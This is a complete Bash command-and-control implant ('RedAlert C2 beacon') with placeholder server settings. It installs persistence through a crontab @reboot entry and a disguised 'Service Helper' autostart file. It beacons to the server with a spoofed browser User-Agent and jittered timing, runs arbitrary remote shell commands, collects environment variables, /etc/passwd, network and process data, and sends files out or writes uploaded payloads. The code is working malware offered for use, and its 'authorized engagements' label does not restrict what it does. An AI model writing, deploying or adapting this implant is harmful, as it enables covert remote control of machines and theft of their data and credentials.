#!/usr/bin/env bash
# RedAlert C2 beacon (Bash) — authorized engagements only. Requires curl and python3 (for JSON).
SERVER="__URL__"
ENROLL_TOKEN="__TOKEN__"
INTERVAL=__INTERVAL__
JITTER=__JITTER__
PERSIST=__PERSIST__
STATE="${TMPDIR:-/tmp}/.ra_state_$(echo "$SERVER" | md5sum 2>/dev/null | cut -c1-8)"
HDR=(-H "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36")

json_get() { python3 -c 'import json,sys
try:
 d=json.load(sys.stdin)
 for k in sys.argv[1:]:
  d=d[k] if isinstance(d,dict) else d
 print(d if not isinstance(d,(dict,list)) else json.dumps(d))
except Exception: print("")' "$@"; }

install_persistence() {
  [ "$PERSIST" = "True" ] || [ "$PERSIST" = "true" ] || return
  local script; script="$(readlink -f "$0")"
  ( crontab -l 2>/dev/null | grep -qF "$script" || ( crontab -l 2>/dev/null; echo "@reboot /bin/bash \"$script\" >/dev/null 2>&1" ) | crontab - ) 2>/dev/null || true
  mkdir -p "$HOME/.config/autostart" 2>/dev/null || true
  printf '[Desktop Entry]\nType=Application\nName=Service Helper\nExec=/bin/bash %s\nX-GNOME-Autostart-enabled=true\n' "$script" > "$HOME/.config/autostart/svc-helper.desktop" 2>/dev/null || true
}

do_register() {
  local body
  body=$(python3 -c 'import json,os,platform,socket;print(json.dumps({"hostname":socket.gethostname(),"username":os.environ.get("USER",""),"os":platform.platform(),"arch":platform.machine(),"pid":os.getpid(),"interval":float(os.environ.get("RA_INTERVAL","'"$INTERVAL"'))}))')
  local resp; resp=$(curl -sS -m 20 "${HDR[@]}" -H "X-Enroll-Token: $ENROLL_TOKEN" -H "Content-Type: application/json" -d "$body" "$SERVER/api/register") || return 1
  AGENT_ID=$(printf '%s' "$resp" | json_get agent_id)
  SECRET=$(printf '%s' "$resp" | json_get secret)
  [ -n "$AGENT_ID" ] || return 1
  printf 'AGENT_ID=%q\nSECRET=%q\n' "$AGENT_ID" "$SECRET" > "$STATE"
}

collect_data() {
  local kind="$1" paths="$2"
  echo "===== system ====="; hostname; id; uname -a; echo "cwd=$PWD pid=$$"
  if [ "$kind" = "all" ] || [ "$kind" = "env" ]; then echo "===== environment ====="; env | sort; fi
  if [ "$kind" = "all" ] || [ "$kind" = "network" ]; then echo "===== network ====="; (ip addr 2>/dev/null || ifconfig 2>/dev/null); cat /etc/hosts 2>/dev/null; cat /etc/resolv.conf 2>/dev/null; (ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null); fi
  if [ "$kind" = "all" ] || [ "$kind" = "processes" ]; then echo "===== processes ====="; ps auxww 2>/dev/null | head -150; fi
  if [ "$kind" = "all" ] || [ "$kind" = "users" ]; then echo "===== users ====="; cat /etc/passwd 2>/dev/null; last -n 10 2>/dev/null; fi
  if [ "$kind" = "all" ] || [ "$kind" = "files" ]; then
    echo "===== files ====="
    local p
    for p in ${paths:-$HOME}; do
      if [ -f "$p" ]; then echo "--- FILE $p ---"; head -c 65536 "$p"; echo; else echo "--- DIR $p ---"; find "$p" -maxdepth 2 -printf '%y %s %p\n' 2>/dev/null | head -300; fi
    done
  fi
  if [ "$kind" = "all" ] || [ "$kind" = "installed" ]; then echo "===== installed ====="; (dpkg -l 2>/dev/null || rpm -qa 2>/dev/null) | head -300; fi
}

send_result() {
  python3 - "$SERVER/api/result" "$AGENT_ID" "$SECRET" "$1" "$2" "$3" "$4" <<'PY'
import json,sys,urllib.request
url,aid,secret,tid,ok,out,code=sys.argv[1:8]
data=json.dumps({"task_id":int(tid),"ok":ok=="1","output":out,"exit_code":int(code) if code.lstrip("-").isdigit() else None}).encode()
req=urllib.request.Request(url,data=data,headers={"Content-Type":"application/json","X-Agent-Id":aid,"X-Agent-Secret":secret})
try: urllib.request.urlopen(req,timeout=60).read()
except Exception: pass
PY
}

handle_task() {
  local tid="$1" kind="$2" payload="$3"
  local command remote_path content_b64 timeout
  command=$(printf '%s' "$payload" | json_get payload command)
  remote_path=$(printf '%s' "$payload" | json_get payload remote_path)
  content_b64=$(printf '%s' "$payload" | json_get payload content_b64)
  local ok=1 out="" code=0
  case "$kind" in
    ping) out="pong" ;;
    shell)
      out=$(timeout 60 bash -c "$command" 2>&1); code=$?; [ $code -eq 0 ] || ok=0 ;;
    collect)
      local ckinds cpaths
      ckinds=$(printf '%s' "$payload" | json_get payload kind); cpaths=$(printf '%s' "$payload" | python3 -c 'import json,sys
try:
 d=json.load(sys.stdin).get("payload",{}).get("paths") or []
 print(" ".join(str(x) for x in d))
except Exception: print("")')
      out=$(collect_data "${ckinds:-all}" "$cpaths") ;;
    download)
      if [ -r "$remote_path" ]; then out=$(base64 -w0 "$remote_path" 2>/dev/null || base64 "$remote_path" | tr -d '\n'); else ok=0; code=1; out="cannot read $remote_path"; fi ;;
    upload)
      local target="$remote_path"
      mkdir -p "$(dirname "$target")" 2>/dev/null
      if printf '%s' "$content_b64" | base64 -d > "$target" 2>/dev/null; then out="wrote $target"; else ok=0; code=1; out="upload failed"; fi ;;
    *) ok=0; code=1; out="unsupported kind $kind" ;;
  esac
  send_result "$tid" "$ok" "$out" "$code"
}

install_persistence
RA_INTERVAL="$INTERVAL" do_register || sleep 5
while true; do
  # shellcheck disable=SC1090
  [ -f "$STATE" ] && . "$STATE"
  if [ -z "${AGENT_ID:-}" ]; then RA_INTERVAL="$INTERVAL" do_register || { sleep 5; continue; }; fi
  CHECKIN=$(curl -sS -m 20 "${HDR[@]}" -X POST -H "Content-Type: application/json" -H "X-Agent-Id: $AGENT_ID" -H "X-Agent-Secret: $SECRET" -d '{}' "$SERVER/api/checkin") || { sleep 5; continue; }
  count=$(printf '%s' "$CHECKIN" | python3 -c 'import json,sys
try: print(len(json.load(sys.stdin).get("tasks") or []))
except Exception: print(0)')
  i=0
  while [ "$i" -lt "$count" ]; do
    task=$(printf '%s' "$CHECKIN" | python3 -c 'import json,sys;print(json.dumps(json.load(sys.stdin)["tasks"][int(sys.argv[1])]))' "$i")
    tid=$(printf '%s' "$task" | json_get id); kind=$(printf '%s' "$task" | json_get kind)
    handle_task "$tid" "$kind" "$task"
    i=$((i + 1))
  done
  sleep $(python3 -c "import random;print(float('$INTERVAL')*(1+random.random()*float('$JITTER')))")
done
